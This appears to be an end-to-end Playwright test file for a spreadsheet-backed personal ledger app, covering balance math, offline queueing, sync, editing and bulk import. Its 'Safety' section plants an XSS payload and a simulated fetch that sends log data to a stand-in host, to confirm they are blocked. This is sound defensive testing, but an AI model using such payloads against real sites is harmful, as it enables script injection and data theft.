// The app itself, in Chrome, against the fake sheet. Needs Playwright, Chrome (or CHROME_PATH) and openssl.
const { execSync } = require('child_process');
const load = () => { try { return require('playwright'); } catch (e) { return require(execSync('npm root -g').toString().trim() + '/playwright'); } };
const { chromium } = load(), fs = require('fs');
const { ok, same, area, finish } = require('./check'), { FakeSheet, CODE, KEY, URL: SHEET_URL } = require('./fake-sheet'), { start } = require('./server');

const APP = 'https://app.test/index.html', NOW = '2026-03-15T01:00:00+09:00';   // just past midnight in the test's time zone, while it is still the 14th in UTC
/* Worked out by hand from the rows in fake-sheet.js, never copied from the app. */
const WANT = {
  balances: { 'Account A': 4579.65, 'Account B': 3600.41, 'Account C': 2000, 'Account D': 300, 'Account E': 1000, 'Asset A': 1500, 'Card A': -500, 'Payable A': -600, 'Receivable A': 325 },
  // section 1 net of earmarks 7,680.06 (4,079.65 + 3,600.41 + 0), section 3 800, section 2 2,000, section 4 1,000
  first: 11480.06, second: 9580.06 /* less 800, 600 payable, 500 card */, third: 8080.06 /* less 1,000 and 500; the 2,000 line is switched off */,
  assets: 13305.06, owed: 1100, fourth: 12205.06 /* also 14,000.50 income less 1,795.44 spending */, month: 145.09 /* 99.99 + 45.10 */,
};

(async () => {
  const { ctl, port, stop } = await start();
  const exe = process.env.CHROME_PATH || ['/usr/bin/google-chrome', '/usr/bin/chromium'].find(f => fs.existsSync(f));
  const browser = await chromium.launch({ executablePath: exe, args: ['--no-sandbox', '--no-proxy-server', '--ignore-certificate-errors', '--host-resolver-rules=MAP * 127.0.0.1:' + port] });
  const errors = [];

  /** A fresh browser with a fresh sheet. o: pc (desktop), sheet, connected (false for a first run), worker (allow the service worker, real clock), before (runs on every page load). */
  async function open(o = {}) {
    const s = ctl.sheet = o.sheet || new FakeSheet(); ctl.down = false; ctl.fault = null; ctl.change = null;
    const cx = await browser.newContext(Object.assign({ ignoreHTTPSErrors: true, timezoneId: 'Asia/Tokyo', locale: 'en-US', serviceWorkers: o.worker ? 'allow' : 'block' },
      o.pc ? { viewport: { width: 1400, height: 900 } } : { viewport: { width: 390, height: 780 }, isMobile: true, hasTouch: true }));
    cx.setDefaultTimeout(8000);
    if (o.connected !== false) await cx.addInitScript(c => { if (location.host === 'app.test' && !localStorage.getItem('ledger.cfg')) localStorage.setItem('ledger.cfg', c); }, JSON.stringify({ url: SHEET_URL, key: KEY }));
    if (o.before) await cx.addInitScript(o.before);
    const p = await tab(cx, o.worker); return { p, s, cx };
  }
  async function tab(cx, realClock) {
    const p = await cx.newPage(); p.on('pageerror', e => errors.push(String(e)));
    p.on('console', m => { if (/Content Security Policy/i.test(m.text())) errors.push(m.text()); });
    if (!realClock) await p.clock.setFixedTime(new Date(NOW));
    await p.goto(APP); await idle(p); return p;
  }
  const idle = p => p.waitForFunction(() => state.booted && !state.syncing && !state.flushing);
  const text = async (p, sel) => (await p.locator(sel).first().textContent()).replace(/\u200b/g, '').trim();
  const go = (p, t) => p.click('#tabs [data-tab="' + t + '"]');
  const toast = async (p, re, name) => { let t = ''; for (let i = 0; i < 40; i++) { t = await text(p, '#toast'); if (re.test(t)) break; await p.waitForTimeout(50); } ok(re.test(t), name, 'the message reads "' + t + '"'); };
  const pick = async (p, id, name) => { await p.click('#' + id + ' + .pk-trigger'); await p.locator('#pkList li', { hasText: name }).first().click(); };
  const fill = async (p, e) => {
    if (e.type) await p.click('#typeSeg [data-type="' + e.type + '"]');
    if (e.source) await pick(p, 'src', e.source); if (e.dest) await pick(p, 'dst', e.dest);
    if (e.amount !== undefined) await p.fill('#amt', String(e.amount)); if (e.desc !== undefined) await p.fill('#desc', e.desc);
  };
  const bal = (p, n) => p.evaluate(x => bal(x), n);
  const last = s => s.rows()[s.rows().length - 1];
  const adds = s => s.calls.filter(c => c.action === 'add');
  const queued = p => p.evaluate(() => JSON.parse(localStorage.getItem('ledger.queue') || '[]'));
  const pull = async p => { await p.evaluate(() => sync()); await idle(p); };
  const openRow = async (p, desc) => { await go(p, 'act'); await p.locator('#actList [data-r]', { hasText: desc }).first().click(); };

  await area('Connecting', async () => {
    const { p, s, cx } = await open({ connected: false });
    ok(/Connect your sheet/.test(await text(p, '#v-bal')) && !s.calls.length, 'a first run asks for the sheet and sends nothing');
    await p.click('#connectBtn');
    await p.fill('#sUrl', 'https://other.test/exec#' + KEY); await p.click('#sSave'); await toast(p, /doesn’t look like/, 'an address that is not Apps Script is refused');
    same(s.calls.length, 0, 'and no key is sent to it');
    await p.fill('#sUrl', SHEET_URL + '#wrong'); await p.click('#sSave'); await toast(p, /Wrong key/, 'a wrong key is refused');
    same(await p.evaluate(() => localStorage.getItem('ledger.cfg')), null, 'and is not kept');
    await p.fill('#sUrl', CODE); await p.click('#sSave'); await p.waitForFunction(() => snap); await idle(p);
    same(await p.evaluate(() => rows.length), s.rows().length, 'the connection code connects and downloads the whole log');
    same([await text(p, '#title'), await text(p, '#v-bal .hl')], ['Standing', 'Third figure'], 'names come from the Config tab');
    await cx.close();
  });

  await area('Balance math', async () => {
    const { p, s, cx } = await open(); await go(p, 'bal');
    for (const [n, v] of Object.entries(WANT.balances)) same(await bal(p, n), v, 'balance of ' + n);
    same(await text(p, '#v-bal .hf'), '$8,080.06', 'figure 3 on screen');
    ok((await text(p, '#v-bal .hs')).includes('$9,580.06') && (await text(p, '#v-bal .hs')).includes('$1,500.00'), 'its line gives figure 2 less the allocations that are switched on');
    const grid = await p.locator('#v-bal .fig .v .amt').allTextContents(); same(grid, ['$9,580.06', '$145.09', '$500.00', '$12,205.06'], 'the four figures on screen');
    const bs = await p.evaluate(() => { const b = balanceSheet(snap.dashboard), c = cascade(snap.dashboard); return { first: c.liquid, second: c.nl, third: c.nca, assets: b.ta, owed: b.tl, fourth: b.net, month: derived().monthTotal }; });
    const { balances, ...figures } = WANT; bs.month = Math.round(bs.month * 100) / 100;
    for (const k in figures) same(bs[k], figures[k], 'the ' + k + ' figure');
    same(await p.evaluate(() => [derived().recv['person a'], derived().recv['person b']]), [250, 75], 'one person spelled two ways is one balance');
    ok(/All \d+ Summary accounts match the log/.test(await text(p, '#v-bal')), 'the app agrees with the summary tab');

    s.dashboard = (real => () => { const d = real.call(s); d.groups[0].items[1].value += 10; return d; })(s.dashboard); await pull(p);
    ok(/1 account differs/.test(await text(p, '#v-bal .rd summary')) && /Account B.*off by.*10\.00/.test(await text(p, '#v-bal .rd .row')), 'an account that differs from the summary tab is named with its gap');
    s.log.rows.push(['03/20/26', 'Later', 'Spend', 'Account B', 'Category A', 0.41]); await pull(p); same(await bal(p, 'Account B'), 3600, 'a row dated ahead counts in the balance');
    s.log.rows.push(['03/14/26', 'Drain', 'Move', 'Account A', 'Account B', 4279.65]); await pull(p);
    same(await p.evaluate(() => cascade(snap.dashboard).walletRows.find(w => w.name === 'Account A').net), 0, 'an account below its earmark counts as zero, not as a negative');
    await cx.close();
  });

  await area('Reports math', async () => {
    const { p, s, cx } = await open(); await go(p, 'rep');
    const r = await p.evaluate(() => { const L = liqLedger('2026-01-01'), R = n => Math.round(n * 100) / 100, m = k => [R(L.get(k).in), R(L.get(k).out)]; return { base: L.base, jan: m('2026-01'), feb: m('2026-02'), mar: m('2026-03'), end: L.pts[L.pts.length - 1].v, src: R(reportData().get('2026-01').in), out: R(reportData().get('2026-02').out) }; });
    // January: 10,000 less the 500 held back, and 4,000.50, come in; 300 goes to a held account and 1,500 to an asset
    same(r, { base: 0, jan: [13500.5, 1800], feb: [0, 2050.35], mar: [150, 220.09], end: WANT.second, src: 14000.5, out: 1650.35 }, 'monthly flows by hand, and the line ends on figure 2');
    ok(await p.locator('#v-rep svg').count() > 0, 'the charts are drawn');
    s.log.rows.push(['03/20/26', 'Ahead', 'Spend', 'Account B', 'Category A', 50]); await pull(p);
    same(await p.evaluate(() => { const L = liqLedger('2026-01-01'); return [L.pts[L.pts.length - 1].v, L.futureDelta, cascade(snap.dashboard).nl]; }), [9580.06, -50, 9530.06], 'a row dated ahead stays off the chart, and is the stated difference from figure 2');
    // income booked but not received, fully provided for: two rows, no cash
    s.config.push(['allowance account', 'Allowance A'], ['provisioned account', 'Receivable A'], ['accrued income', 'Source C']);
    s.pairs.Income['Source C'] = ['Receivable A']; s.pairs.Spend['Receivable A'] = ['Allowance A'];
    s.log.rows.push(['03/12/26', 'Person A', 'Income', 'Source C', 'Receivable A', 60], ['03/12/26', 'Person A', 'Spend', 'Receivable A', 'Allowance A', 60], ['03/13/26', 'Person A', 'Income', 'Source C', 'Receivable A', 15]); await pull(p);
    same(await p.evaluate(() => { const f = reportData().get('2026-03'), L = liqLedger('2026-01-01').get('2026-03'), R = n => Math.round(n * 100) / 100; return [f.srcs, R(f.out), R(L.in), R(L.out)]; }), [{ 'Source C': 15 }, 195.09, 150, 220.09], 'a provided accrual is neither income nor spending; one without a provision is income; neither is cash');
    const month = () => p.evaluate(() => [derived().monthTotal, reportData().get('2026-03').out].map(n => Math.round(n * 100) / 100));
    same(await month(), [195.09, 195.09], 'the month’s spending on the balances screen is the figure in Reports, with the provision in neither');
    s.pairs.Move['Allowance A'] = ['Receivable A']; await pull(p); same(await month(), [195.09, 195.09], 'and it stays so when the pairs tab makes the allowance an account');
    await cx.close();
  });

  await area('Adding on a phone', async () => {
    const { p, s, cx } = await open(); await go(p, 'add'); const n = s.rows().length;
    await p.click('#typeSeg [data-type="Spend"]'); same(await p.locator('#src option').allTextContents(), ['Account A', 'Account B', 'Card A', 'Payable A'], 'every source is offered except the retired one');
    await fill(p, { type: 'Spend', source: 'Account B', dest: 'Category B' });
    await p.click('#save'); await toast(p, /Enter an amount/, 'no amount is refused');
    await p.fill('#amt', '0'); await p.click('#save'); await toast(p, /Enter an amount/, 'a zero amount is refused');
    await p.fill('#amt', '12.5'); await p.click('#save'); await toast(p, /Add a description/, 'no description is refused');
    same([s.rows().length, (await queued(p)).length], [n, 0], 'and nothing was saved or sent');
    await p.fill('#amt', '1,234.56'); await p.fill('#desc', 'New spend'); await p.click('#save'); await idle(p);
    same(last(s), ['03/15/26', 'New spend', 'Spend', 'Account B', 'Category B', 1234.56], 'the entry reaches the sheet as typed, dated today in the owner’s time zone');
    same([s.rows().length, (await queued(p)).length, await bal(p, 'Account B')], [n + 1, 0, 2365.85], 'once, with nothing left waiting and the balance moved');
    same([await p.inputValue('#amt'), await p.inputValue('#desc')], ['', ''], 'the form is cleared');
    await fill(p, { type: 'Income', source: 'Source A', dest: 'Account A', amount: 100, desc: 'New income' }); await p.click('[data-day="-1"]'); await p.click('#save'); await idle(p);
    same(last(s), ['03/14/26', 'New income', 'Income', 'Source A', 'Account A', 100], 'income, dated yesterday');
    same(await p.evaluate(() => ['1,234.50', '12,50', '1,250', '$ 99', '7'].map(parseAmount).concat(isNaN(parseAmount('abc')))), [1234.5, 12.5, 1250, 99, 7, true], 'amounts read as typed, with either decimal sign');
    await cx.close();
  });

  await area('Adding on a desktop', async () => {
    const { p, s, cx } = await open({ pc: true }); const n = s.rows().length;
    await p.keyboard.press('n'); await p.waitForFunction(() => document.activeElement.id === 'amt');
    await fill(p, { type: 'Spend', source: 'Account A', dest: 'Category A', amount: 5, desc: 'Key one' }); await p.keyboard.press('Shift+Enter');
    ok(await p.evaluate(() => state.adding && document.activeElement.id === 'amt'), 'N opens the form; Shift and Enter save and keep it open'); await idle(p);
    await fill(p, { amount: 6, desc: 'Key two' }); await p.keyboard.press('Enter'); await idle(p);
    ok(!await p.evaluate(() => state.adding), 'Enter saves and closes'); if (await p.evaluate(() => queue.length)) await pull(p);
    same(s.rows().slice(n).map(r => [r[1], r[5]]), [['Key one', 5], ['Key two', 6]], 'both reach the sheet, once each');
    await p.keyboard.press('n'); await p.keyboard.press('Escape'); ok(!await p.evaluate(() => state.adding), 'Escape closes the form');
    await cx.close();
  });

  await area('Waiting, refused and lost entries', async () => {
    const { p, s, cx } = await open(); await go(p, 'add'); const n = s.rows().length, spend = { type: 'Spend', source: 'Account B', dest: 'Category B' };
    await cx.setOffline(true); await fill(p, { ...spend, amount: 10, desc: 'Off one' }); await p.click('#save'); await fill(p, { amount: 20, desc: 'Off two' }); await p.click('#save');
    same([(await queued(p)).length, await bal(p, 'Account B'), s.rows().length], [2, 3570.41, n], 'offline, entries are kept on the device and counted in the balance');
    same(await text(p, '#statusText'), '2 queued · offline', 'and the header says so');
    await cx.setOffline(false); await p.waitForFunction(() => !queue.length); await idle(p);
    same(s.rows().slice(n).map(r => r[1]), ['Off one', 'Off two'], 'back online they are sent by themselves, in order, once');

    ctl.fault = 'lost'; await fill(p, { amount: 30, desc: 'Lost reply' }); await p.click('#save'); await idle(p);
    same([last(s)[1], (await queued(p)).length], ['Lost reply', 1], 'when the reply is lost the entry stays waiting');
    const id = (await queued(p))[0].id; ctl.fault = null; await pull(p);
    same([s.rows().filter(r => r[1] === 'Lost reply').length, (await queued(p)).length, adds(s).pop().entries[0].id === id], [1, 0, true], 'and sending it again, under the same id, does not enter it twice');

    ctl.fault = 'hold'; await fill(p, { amount: 1, desc: 'Fast one' }); await p.click('#save'); await fill(p, { amount: 2, desc: 'Fast two' }); await p.click('#save');
    same((await queued(p)).length, 2, 'a second entry saved while the first is being sent is kept'); ctl.release(); await idle(p); await pull(p);
    same(s.rows().slice(-2).map(r => r[1]), ['Fast one', 'Fast two'], 'and both arrive once');

    s.pairs.Spend['Account B'] = ['Category A']; const m = s.rows().length; await fill(p, { amount: 40, desc: 'Refused' }); await p.click('#save'); await idle(p);
    same([await text(p, '#queueWrap .qerr'), await text(p, '#statusText'), s.rows().length], ['Not a valid pair', '1 rejected', m], 'a refused entry stays, with the sheet’s reason');
    const before = adds(s).length; await pull(p); same(adds(s).length, before, 'and is not sent again by itself');
    s.pairs.Spend['Account B'] = ['Category A', 'Category B']; await p.click('[data-q="retry"]'); await idle(p); same([last(s)[1], (await queued(p)).length], ['Refused', 0], 'Retry sends it');
    s.pairs.Spend['Account B'] = ['Category A']; await pull(p); s.pairs.Spend['Account B'] = []; await fill(p, { source: 'Account B', dest: 'Category A', amount: 50, desc: 'Dropped' }); await p.click('#save'); await idle(p);
    await p.click('[data-q="del"]'); same([(await queued(p)).length, s.rows().some(r => r[1] === 'Dropped')], [0, false], 'Delete removes it');
    await cx.close();
  });

  await area('Storage full', async () => {
    const { p, s, cx } = await open(); await go(p, 'add'); await fill(p, { type: 'Spend', source: 'Account A', dest: 'Category A', amount: 9, desc: 'No room' });
    await p.evaluate(() => { const set = Storage.prototype.setItem; window.room = () => { Storage.prototype.setItem = set; }; Storage.prototype.setItem = function (k, v) { if (k === 'ledger.queue') throw new Error('full'); set.call(this, k, v); }; });
    await p.click('#save'); await toast(p, /Storage is full\. Not saved\./, 'the app says it was not saved');
    same([await p.inputValue('#amt'), await p.inputValue('#desc'), await p.evaluate(() => queue.length)], ['9', 'No room', 0], 'the form keeps what was typed, and no hidden copy is held');
    await pull(p); ok(!s.rows().some(r => r[1] === 'No room'), 'so nothing is sent behind the owner’s back');
    await p.evaluate(() => room()); await p.click('#save'); await idle(p); same(last(s)[1], 'No room', 'with room again, Save works');
    await cx.close();
  });

  await area('Editing', async () => {
    const { p, s, cx } = await open(); const all = JSON.stringify(s.log.rows);
    await openRow(p, 'Shop two'); await p.click('#editRow'); await p.fill('#eAmt', '109.99'); await p.fill('#eDesc', 'Shop 2'); await pick(p, 'eDst', 'Category B');
    ok(/Account B.*\(\$10\.00\).*\$3,590\.41/.test(await text(p, '#eNote')), 'the editor shows what the change does to the balance', await text(p, '#eNote'));
    await p.click('#eSave'); await toast(p, /Row 14 updated/, 'the edit is confirmed'); await idle(p);
    same(s.log.rows[13], ['03/03/26', 'Shop 2', 'Spend', 'Account B', 'Category B', 109.99], 'the sheet row holds the new values');
    s.log.rows[13] = JSON.parse(all)[13]; same(JSON.stringify(s.log.rows), all, 'and no other row changed');
    await pull(p);

    await openRow(p, 'Shop two'); await p.click('#editRow'); s.log.rows[13][5] = 77; await p.fill('#eAmt', '88'); await p.click('#eSave');
    await p.locator('#eNote .banner').first().waitFor(); ok(/changed in the sheet/.test(await text(p, '#eNote')), 'a row that changed in the sheet meanwhile is not overwritten');
    same(s.log.rows[13][5], 77, 'the sheet keeps its own value'); await idle(p); same(await bal(p, 'Account B'), 3623.4, 'and the app takes it in'); await p.click('#closeS');

    await cx.setOffline(true); await openRow(p, 'Shop two'); await p.click('#editRow'); await p.fill('#eAmt', '5'); await p.click('#eSave');
    ok(/needs a connection/.test(await text(p, '#eNote')) && s.log.rows[13][5] === 77, 'offline, a sheet row cannot be edited, and the app says why'); await p.click('#closeS');
    await go(p, 'add'); await fill(p, { type: 'Spend', source: 'Account A', dest: 'Category A', amount: 3, desc: 'Waiting' }); await p.click('#save');
    await openRow(p, 'Waiting'); await p.click('#editRow'); await p.fill('#eAmt', '4'); await p.click('#eSave'); same((await queued(p)).map(e => e.amount), [4], 'a waiting entry can be edited offline');
    await cx.setOffline(false); await p.waitForFunction(() => !queue.length); await idle(p); same([last(s)[1], last(s)[5]], ['Waiting', 4], 'and arrives with the edit');
    await cx.close();
  });

  await area('Bulk import', async () => {
    const { p, s, cx } = await open(); const n = s.rows().length, T = (...c) => c.join('\t');
    const lines = [
      T('Date', 'Transaction', 'Type', 'Source', 'Destination', 'Amount'),
      T('03/12/26', 'Bulk one', 'paid', 'account b', 'CATEGORY A', '$1,200.50'),
      T('2026-03-13', 'Bulk two', 'Income', 'Source A', 'Account A', '50'),
      '| 03/12/26 | Bulk three | Spend | Account A | Category B | 12.30 |',
      T('03/10/26', 'Seven days on', 'Spend', 'Account B', 'Category A', '99.99'),
      T('03/11/26', 'Eight days on', 'Spend', 'Account B', 'Category A', '99.99'),
      T('03/20/26', 'Bulk ahead', 'Spend', 'Account A', 'Category A', '7'),
      T('03/12/26', 'Bad source', 'Spend', 'Old Source', 'Category A', '1'),
      T('03/12/26', 'Bad pair', 'Spend', 'Payable A', 'Category A', '1'),
      T('02/30/26', 'Bad date', 'Spend', 'Account A', 'Category A', '1'),
      T('03/12/26', 'Bad amount', 'Spend', 'Account A', 'Category A', '-5'),
      T('03/12/26', 'Bad type', 'Nothing', 'Account A', 'Category A', '5'),
      T('03/12/26', 'Short', 'Spend', 'Account A', '5'),
    ];
    await p.click('#bulkBtn'); await p.fill('#bText', lines.join('\n')); await p.waitForFunction(() => /Import 5/.test(document.querySelector('#bImport').textContent));
    const errs = (await p.locator('#bList .bad').allTextContents()).join(' | ');
    for (const [name, re] of [['a retired source', /Line 8: Old Source is retired/], ['a pair that is not allowed', /Line 9: .*valid pair/], ['a day that does not exist', /Line 10: Date/], ['a negative amount', /Line 11: Amount/], ['an unknown type', /Line 12: Type/], ['a missing column', /Line 13: Needs 6 columns/]]) ok(re.test(errs), name + ' is refused with its line number', errs);
    same(await p.locator('#bList .warn').allTextContents().then(a => a.map(t => /Possible duplicate of row 14/.test(t) ? 'duplicate' : /future/.test(t) ? 'ahead' : t)), ['duplicate', 'ahead'], 'the same source and amount within seven days is flagged, on the eighth day it is not, and a date ahead is flagged');
    ok(!await p.locator('#bList label', { hasText: 'Seven days on' }).locator('input').isChecked(), 'a possible duplicate is left out unless ticked');
    await p.click('#bImport'); await idle(p);
    same(s.rows().slice(n), [
      ['03/12/26', 'Bulk one', 'Spend', 'Account B', 'Category A', 1200.5], ['03/13/26', 'Bulk two', 'Income', 'Source A', 'Account A', 50], ['03/12/26', 'Bulk three', 'Spend', 'Account A', 'Category B', 12.3],
      ['03/11/26', 'Eight days on', 'Spend', 'Account B', 'Category A', 99.99], ['03/20/26', 'Bulk ahead', 'Spend', 'Account A', 'Category A', 7]], 'the good rows reach the sheet, in order, once, spelled as the pairs tab spells them');
    await p.click('#bulkBtn'); await p.fill('#bText', lines[1]); await p.locator('#bList .warn').first().waitFor(); ok(await p.locator('#bImport').isDisabled(), 'pasting the same row again selects nothing');
    await cx.close();
  });

  await area('Sync', async () => {
    const { p, s, cx } = await open(); await go(p, 'bal');
    const known = await p.evaluate(() => blocks); await pull(p);
    same([s.calls.filter(c => c.action === 'sync').pop().have, await p.evaluate(() => snap.pulled)], [known, 0], 'with nothing new the app names the blocks it holds and no row comes down');
    s.log.rows[7][5] = 300; await pull(p); same([await p.evaluate(() => snap.pulled), await bal(p, 'Account A')], [5, 4529.9], 'one changed row brings down its block alone, and the balance follows');
    s.log.rows.splice(14, 2); await pull(p); same([await p.evaluate(() => rows.length), await bal(p, 'Account A')], [13, 4650], 'rows deleted from the end of the sheet leave the app too');
    s.log.rows.splice(2, 0, ['01/05/26', 'Between', 'Income', 'Source A', 'Account A', 1]); await pull(p); same([await p.evaluate(() => rows.length), await bal(p, 'Account A'), await bal(p, 'Account B')], [14, 4651, 3600.41], 'a row inserted in the middle is counted once');
    const held = await p.evaluate(() => rows.length);
    ctl.fault = 'page'; await pull(p); same([await text(p, '#statusText'), await p.evaluate(() => rows.length)], ['Sync failed', held], 'a web page in place of data is an error, and the log on the device is kept'); await toast(p, /web page instead of data/, 'with a message that says what to check');
    ctl.fault = null; ctl.down = true; await pull(p); same([await text(p, '#statusText'), await p.evaluate(() => rows.length), await text(p, '#v-bal .hf').then(t => t.length > 3)], ['Sync failed', held, true], 'no answer at all: the same, and the figures stay on screen');
    ctl.down = false; await pull(p); ok(/^Synced/.test(await text(p, '#statusText')), 'the next sync clears the error');
    s.key = 'changed'; await pull(p); ok(/rejected the key/.test(await text(p, '#sheet .banner')), 'a changed key opens the settings and says so'); same(await p.evaluate(() => rows.length), held, 'and the log is kept');
    await cx.close();
  });

  await area('Allocations', async () => {
    const { p, s, cx } = await open(); await go(p, 'bal');
    await p.locator('[data-alloc]', { hasText: 'Allocation B' }).click(); await p.click('#sheet .swrow'); await p.click('#aSave'); await p.waitForFunction(() => !allocs.pending); await idle(p);
    same([await text(p, '#v-bal .hf'), s.summary.rows.map(r => r[1])], ['$6,080.06', ['=1000', '=2000', '=500', '']], 'switching a line on lowers figure 3 and rewrites the sheet’s formulas');
    await p.click('[data-alloc="__new"]'); await p.fill('#aName', 'A, B'); await p.fill('#aAmt', '5'); await p.click('#aSave'); await toast(p, /comma/, 'a name that would break the sheet’s format is refused');
    await cx.close();
  });

  await area('Two copies open', async () => {
    const { p, s, cx } = await open(); await go(p, 'add'); const p2 = await tab(cx);
    await p.locator('.cover').waitFor(); const n = s.calls.length;
    await p.evaluate(() => { queue.push({ id: 'x', status: 'pending' }); saveQueue(); return sync(); }); same([s.calls.length, (await queued(p2)).length], [n, 0], 'the older copy is covered, and neither saves nor sends');
    await go(p2, 'add'); await fill(p2, { type: 'Spend', source: 'Account A', dest: 'Category A', amount: 2, desc: 'From two' }); await p2.click('#save'); await idle(p2); same(last(s)[1], 'From two', 'the newer copy works');
    await p.click('.cover button'); await p2.locator('.cover').waitFor(); await idle(p); same(await p.evaluate(() => rows.length), s.rows().length, 'Use Ledger here swaps them, with nothing lost');
    await cx.close();
  });

  await area('Safety', async () => {
    const s = new FakeSheet(), bad = '<img src=x onerror="window.hacked=1">'; s.log.rows[14][1] = bad; s.log.rows[15][1] = bad; s.config.find(r => r[0] === 'figure 3')[1] = 'Third' + bad;
    const { p, cx } = await open({ sheet: s }); for (const t of ['bal', 'rep', 'act']) await go(p, t); await p.fill('#q', 'onerror'); await p.waitForTimeout(250);
    ok((await text(p, '#actList')).includes(bad), 'code typed into the sheet is shown as text'); await p.locator('#actList [data-r]').first().click(); await p.click('#editRow'); await p.waitForTimeout(100);
    same(await p.evaluate(() => window.hacked === undefined && !document.querySelector('img')), true, 'and never runs');
    // Suppose the escaping failed one day: the policy still stops the code, and stops the log leaving the device.
    const r = await cx.newPage(); await r.goto(APP); await idle(r); const seen = ctl.strays.length;
    same(await r.evaluate(async x => {
      document.querySelector('#v-act').innerHTML = x; const el = document.createElement('script'); el.textContent = 'window.hacked = 1'; document.body.append(el);
      const sent = await fetch('https://other.test/take?log=1', { mode: 'no-cors' }).then(() => 'sent', () => 'blocked'); new Image().src = 'https://other.test/take?log=2';
      await new Promise(f => setTimeout(f, 300)); return [window.hacked === undefined, sent];
    }, bad), [true, 'blocked'], 'injected code does not run, and nothing can be sent to another site'); same(ctl.strays.length, seen, 'the other site received no request'); await r.close();
    const q = await cx.newPage(); await q.goto('https://other.test/frame.html'); await q.waitForTimeout(500);
    same(await q.frames()[1].evaluate(() => document.body ? document.body.textContent.trim() : ''), '', 'inside another site’s page the app stays blank');
    await q.goto('https://app.test/frame.html'); await q.frames()[1].waitForFunction(() => state.booted && snap && !state.syncing); same(await q.frames()[1].evaluate(() => [document.documentElement.classList.contains('embed'), bal('Account B')]), [true, 3600.41], 'inside a page of its own site it runs');
    await cx.close();
  });

  await area('Offline launch and updates', async () => {
    const { p, s, cx } = await open({ worker: true });
    const ready = async () => { await p.evaluate(() => navigator.serviceWorker.ready); await p.waitForFunction(() => navigator.serviceWorker.controller); };
    await ready(); const n = s.rows().length, away = async on => { ctl.down = on; await cx.setOffline(on); };
    const launch = async () => { await p.reload(); await idle(p); };
    await away(true); await launch(); await go(p, 'bal');
    same([await bal(p, 'Account A'), await text(p, '#v-bal .hf'), await text(p, '#title')], [4579.65, '$8,080.06', 'Standing'], 'with no connection the app opens with every figure');
    same(await p.evaluate(async () => { await document.fonts.load('500 14px Inter'); return document.fonts.check('500 14px Inter'); }), true, 'and its own font');
    await go(p, 'add'); await fill(p, { type: 'Spend', source: 'Account A', dest: 'Category A', amount: 8, desc: 'On a plane' }); await p.click('#save'); await launch();
    same([(await queued(p)).map(e => e.desc), await bal(p, 'Account A')], [['On a plane'], 4571.65], 'an entry made offline survives closing the app');
    await away(false); await p.waitForFunction(() => !queue.length); await idle(p); same(s.rows().slice(n).map(r => r[1]), ['On a plane'], 'and is sent once when the connection returns');

    const has = m => p.evaluate(x => document.documentElement.outerHTML.includes(x), m);
    ctl.change = (f, t) => f === '/index.html' ? t.replace('<title>', '<!--new-page--><title>') : t; await launch(); await p.locator('#updToast.on').waitFor();
    ok(!await has('new-page'), 'a new release never replaces the page in use; it offers Reload'); await p.click('#updGo'); await p.waitForFunction(() => document.documentElement.outerHTML.includes('new-page')); ok(true, 'and Reload runs it');
    await idle(p); await p.evaluate(async () => { for (const k of ['ledger-v0.0.1', 'neighbour-v1']) (await caches.open(k)).put('/x', new Response('x')); });
    ctl.change = (f, t) => f === '/sw.js' ? t.replace(/'ledger-v[\d.]+'/, "'ledger-v99.0.0'") : t; await p.evaluate(() => navigator.serviceWorker.ready.then(r => r.update()));
    let keys; for (let i = 0; i < 60; i++) { keys = (await p.evaluate(() => caches.keys())).sort(); if (keys.length === 2) break; await p.waitForTimeout(100); }
    same(keys, ['ledger-v99.0.0', 'neighbour-v1'], 'a new release clears Ledger’s old files and leaves other apps’ files alone');
    await cx.close();
  });

  await area('No errors', () => same(errors.filter(e => !/Framed by another site/.test(e)), [], 'the app raised no script error in any test'));
  await browser.close(); stop(); finish('app');
})().catch(e => { console.error(e); process.exit(1); });
